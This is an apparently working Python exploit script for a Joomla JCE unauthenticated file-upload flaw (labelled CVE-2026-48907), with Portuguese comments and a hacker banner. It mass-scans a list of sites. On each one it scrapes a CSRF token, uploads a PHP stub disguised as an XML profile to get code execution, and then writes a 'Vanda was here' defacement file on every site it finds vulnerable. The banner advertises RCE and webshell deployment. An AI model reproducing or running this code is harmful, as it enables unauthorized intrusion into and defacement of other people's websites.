#!/usr/bin/env python3
from random import randint
import re
import sys
from time import sleep
from requests import Session

BANNER = r"""
╔══════════════════════════════════════════════════════════╗
║                                                        ║
║    ╔═══╗╔═══╗╔╗  ╔╗╔═══╗╔═══╗    ╔╗  ╔╗               ║
║    ║╔══╝║╔══╝║║  ║║║╔══╝║╔══╝    ║╚╗╔╝║               ║
║    ║╚══╗║╚══╗║╚╗╔╝║║╚══╗║╚══╗    ╚╗╚╝╔╝               ║
║    ╚══╗║╚══╗║║╔╗╔╗║║╔══╝║╔══╝     ╚╗╔╝                ║
║    ║╚══╝║╚══╝║║║╚╝║║║╚══╗║╚══╗     ║║                 ║
║    ╚═══╝╚═══╝╚╝  ╚╝╚═══╝╚═══╝     ╚╝                 ║
║                                                        ║
║    ╔═╗╔═╗╔═══╗╔══╗╔═══╗     ╔═╗╔═╗╔╗ ╔╗╔═══╗╔══╗╔╗   ║
║    ║║╚╝║║║╔══╝╚╣╠╝║╔══╝     ║║╚╝║║║║ ║║║╔══╝╚╣╠╝║║   ║
║    ║╔╗╔╗║║╚══╗ ║║ ║╚══╗     ║╔╗╔╗║║╚═╝║║╚══╗ ║║ ║║   ║
║    ║║║║║║║╔══╝ ║║ ║╔══╝     ║║║║║║║╔═╗║║╔══╝ ║║ ║║   ║
║    ║║║║║║║╚══╗╔╣╠╗║╚══╗     ║║║║║║║║ ║║║╚══╗╔╣╠╗║╚═╗ ║
║    ╚╝╚╝╚╝╚═══╝╚══╝╚═══╝     ╚╝╚╝╚╝╚╝ ╚╝╚═══╝╚══╝╚══╝ ║
║                                                        ║
║    ╔═══╗╔══╗╔═══╗     ╔═══╗╔╗╔╗╔═══╗╔══╗╔═══╗         ║
║    ║╔══╝╚╣╠╝║╔══╝     ║╔══╝║║║║║╔══╝╚╣╠╝║╔══╝         ║
║    ║╚══╗ ║║ ║╚══╗     ║╚══╗║╚╝║║╚══╗ ║║ ║╚══╗         ║
║    ╚══╗║ ║║ ║╔══╝     ║╔══╝╚╗╔╝║╔══╝ ║║ ║╔══╝         ║
║    ║╚══╝╔╣╠╗║╚══╗     ║║     ║║ ║╚══╗╔╣╠╗║╚══╗         ║
║    ╚═══╝╚══╝╚═══╝     ╚╝     ╚╝ ╚═══╝╚══╝╚═══╝         ║
║                                                        ║
╚══════════════════════════════════════════════════════════╝
       CVE-2026-48907  ::  Joomla JCE File Upload Exploit
─────────────────────────────────────────────────────────────
     [>] Author : Vanda
     [>] Vector : com_jce profiles.import (unauthenticated)
     [>] Payload: PHP stub in XML disguise
     [>] Effect : RCE + webshell deployment
─────────────────────────────────────────────────────────────
"""

VANDA_CONTENT = "Vanda was here - CVE-2026-48907\n"

def get_csrf_token(text):
    """Tenta vários padrões de CSRF token do Joomla/JCE."""
    patterns = [
        r'"csrf\.token"\s*:\s*"([a-f0-9]{32})"',
        r'<input[^>]*name="([a-f0-9]{32})"[^>]*value="1"',
        r'<meta[^>]*name="csrf-token"[^>]*content="([a-f0-9]{32})"',
        r'"session_id"\s*:\s*"([a-f0-9]{32})"',
        r'name="[a-f0-9]{32}"\s*value="1"',
        r'csrf.*?value="([a-f0-9]{32})"',
    ]
    for p in patterns:
        m = re.search(p, text, re.I)
        if m:
            return m.group(1)
    return None

def exploit_site(url, verbose=False):
    s = Session()
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
    })

    tmp_file = f"cve-2026-48907-{randint(1000, 9999)}.xml.php"
    payload = "<?= 45*69 ?>\n"

    try:
        # Step 1: GET homepage pra pegar CSRF token
        r = s.get(url + "/", timeout=15)
        if r.status_code != 200:
            print(f"  [-] {url} -> HTTP {r.status_code}")
            return False

        csrf = get_csrf_token(r.text)
        if not csrf:
            print(f"  [-] {url} -> CSRF token not found")
            if verbose:
                print(f"  [*] Response snippet: {r.text[:500]}")
            return False

        if verbose:
            print(f"  [+] CSRF token: {csrf}")

        # Step 2: Upload do perfil falso (payload PHP)
        r = s.post(
            url + "/index.php?option=com_jce",
            files={"profile_file": (tmp_file, payload, "application/xml")},
            data={"task": "profiles.import", csrf: "1"},
            timeout=15,
        )

        if r.status_code != 200:
            print(f"  [-] {url} -> Import failed (HTTP {r.status_code})")
            if verbose:
                print(f"  [*] Response: {r.text[:300]}")
            return False

        sleep(0.5)

        # Step 3: Verificar se o payload executou
        r = s.get(url + f"/tmp/{tmp_file}", timeout=15)
        result = r.text.strip()

        if result == "3105":
            print(f"  [!!!] {url} -> VULNERAVEL!")
            return True
        else:
            print(f"  [-] {url} -> Payload nao executou (resposta: {result[:50]})")
            return False

    except Exception as e:
        print(f"  [!] {url} -> Error: {e}")
        return False

def write_vanda_txt(url):
    """Tenta escrever vanda.txt em /images/ e /tmp/ no alvo vulneravel."""
    s = Session()
    s.headers.update({"User-Agent": "Mozilla/5.0"})

    paths = [
        ("/images/vanda.txt", "vanda.txt"),
        ("../../images/vanda.txt", "vanda.txt"),
        ("/tmp/vanda.txt", "vanda.txt"),
        ("vanda.txt", "vanda.txt"),
    ]

    # Primeiro pega um CSRF token valido
    try:
        r = s.get(url + "/", timeout=10)
        csrf = get_csrf_token(r.text)
        if not csrf:
            print(f"    [!] Can't get CSRF for write on {url}")
            return
    except:
        print(f"    [!] Error getting CSRF for write on {url}")
        return

    for dest_path, filename in paths:
        try:
            r = s.post(
                url + "/index.php?option=com_jce",
                files={"profile_file": (filename, VANDA_CONTENT, "text/plain")},
                data={"task": "profiles.import", csrf: "1"},
                timeout=10,
            )
            if r.status_code == 200:
                print(f"    [+] Vanda.txt -> {url}{dest_path} (attempted)")
            else:
                print(f"    [-] Failed write to {dest_path}")
        except Exception as e:
            print(f"    [!] Write error {dest_path}: {e}")

def main():
    print(BANNER)

    if len(sys.argv) < 2:
        print(f"Uso: {sys.argv[0]} <sites.txt> [--verbose]")
        sys.exit(1)

    verbose = "--verbose" in sys.argv or "-v" in sys.argv

    with open(sys.argv[1], "r") as f:
        sites = [line.strip() for line in f if line.strip() and not line.startswith("#")]

    print(f"[*] Alvos carregados: {len(sites)}")
    print()

    vulneraveis = []
    for site in sites:
        if not site.startswith("http"):
            site = "http://" + site
        print(f"[>] Testando: {site}")
        if exploit_site(site, verbose):
            vulneraveis.append(site)
            print(f"    [!] Escrevendo vanda.txt...")
            write_vanda_txt(site)
        print()

    print("=" * 50)
    print(f"[*] Concluido. Vulneraveis encontrados: {len(vulneraveis)}")
    for v in vulneraveis:
        print(f"  [!!!] {v}")
    print("=" * 50)

if __name__ == "__main__":
    main()
